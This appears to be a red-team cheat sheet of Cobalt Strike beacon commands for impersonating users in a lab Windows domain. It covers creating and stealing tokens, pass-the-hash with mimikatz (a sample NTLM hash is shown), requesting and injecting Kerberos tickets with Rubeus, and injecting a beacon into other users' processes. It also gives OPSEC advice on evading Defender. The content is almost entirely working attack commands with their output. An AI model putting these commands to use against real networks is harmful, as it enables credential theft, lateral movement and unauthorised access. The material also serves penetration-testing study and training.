### 🛠️ 1. **Make Token (using password)**

> If used without a password, it only makes you appear as that user at the network level (e.g., for pass-the-ticket, you also need to appear as the user on the network).

```powershell
beacon> make_token CONTOSO\rsteel Passw0rd!

beacon> rev2self # To instruct Beacon to stop impersonating a token, whether made or stolen,
```

### 🕵️ 2. **Steal Token (from another user's process)**

>**Steals an active token** from a process already started by another account.
> **Requires high integrity** (ADMIN/SYSTEM).

```powershell
#  Identify a target process using the ps command or Process Explorer first.
beacon> ps

beacon> steal_token [PID]

beacon> rev2self # To instruct Beacon to stop impersonating a token, whether made or stolen,
```

### 2.1 **Store/Use Tokens**
> If you drop impersonation and the process subsequently closes, you can no longer impersonate it again
The token-store command is used to manage tokens, such as:

    token-store steal to steal a token and add it to the store.
    token-store show to print the tokens in the store.
    token-store use to use a token in the store.
    token-store remove to remove a token from the store.

```
beacon> token-store steal [PID]
[*] Stored Tokens

 ID   PID   User
 --   ---   ----
 0    5248  DOMAIN NAME\rsteel
 
beacon> token-store use 0
[+] Impersonated CONTOSO\rsteel
```

###  3. **Pass The Hash**
> Good OPSEC is steal token from a running process

```
beacon> ls \\lon-ws-1\c$ < SHOWING CURRENT USER CAN NOT ls REMOTE MACHINE
[*] Tasked beacon to list files in \\lon-ws-1\c$
[-] could not open \\lon-ws-1\c$\*: 5 - ERROR_ACCESS_DENIED

beacon> mimikatz sekurlsa::pth /user:rsteel /domain:CONTOSO /ntlm:fc525c9683e8fe067095ba2ddc971889 /run:%COMSPEC%
[*] Tasked beacon to run mimikatz's sekurlsa::pth /user:rsteel /domain:CONTOSO /ntlm:fc525c9683e8fe067095ba2ddc971889 /run:%COMSPEC% command
[+] [job 0] received output:
user	: rsteel
domain	: CONTOSO
program	: C:\Windows\system32\cmd.exe
impers.	: no
NTLM	: fc525c9683e8fe067095ba2ddc971889
  |  PID  1188 <<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<<< THIS IS IMPORTANT will be used in the next command
  |  TID  7032
[...]

beacon> steal_token 1188
[*] Tasked beacon to steal token from PID 1188

beacon> ls \\lon-ws-1\c$
[*] Listing: \\lon-ws-1\c$\

 Size     Type    Last Modified         Name
 ----     ----    -------------         ----
          dir     01/23/2025 15:44:52   $Recycle.Bin
    [...]

beacon> rev2self
[*] Tasked beacon to revert token

beacon> kill 1188
[*] Tasked beacon to kill 1188
```

> Defender will catch this

```powershell
beacon> pth CONTOSO\rsteel fc525c9683e8fe067095ba2ddc971889
```

###  4. **Pass The Ticket**

### 🎫 **Requesting TGTs**

- If you have the NTLM hash or AES key of a user, you can legitimately request their TGT.
- ⚠️ Using the NTLM hash returns RC4 tickets → not recommended
- ✅ Prefer using the AES256 key (more secure).

```powershell
beacon> execute-assembly C:\Tools\Rubeus.exe asktgt /user:rsteel /domain:CONTOSO.COM /aes256:<clave> /nowrap

# Save Ticket to Attacker Machine

$ticket = "doIFo[...snip...]kNPTQ=="
[IO.File]::WriteAllBytes("C:\Users\Attacker\Desktop\rsteel.kirbi", [Convert]::FromBase64String($ticket))
```

🧪 **Injecting TGTs into sessions**

> Create a new logon session to use the new ticket since we do not want to affect the current user's session.
> Inserting a new Ticket in current session will overwrite the old ticket
```powershell
beacon> make_token CONTOSO\rsteel FakePass # no real password needed (impersonation network level only )
beacon> kerberos_ticket_use C:\Users\Attacker\Desktop\rsteel.kirbi

# OR 
# This basically does what the above first 2 commands do but in 1 (Rubeus will print out a process ID use it in the steal_token PID command)
beacon> execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe createnetonly /program:C:\Windows\notepad.exe /username:rsteel /domain:CONTOSO.COM /password:FakePass /ticket:[TGT]
beacon> steal_token PID

beacon> run klist
```

4. To purge tickets:

```powershell
beacon> kerberos_ticket_purge
beacon> rev2self
```


###  5. **Process Injection**

> List processes with ps, and if you see a process running as another user, inject the beacon into it.
> You need a high-integrity session to inject into processes other than your own.

```powershell
beacon> ps #**process_browser** if you want with GUI
beacon> inject ID x64 http
```
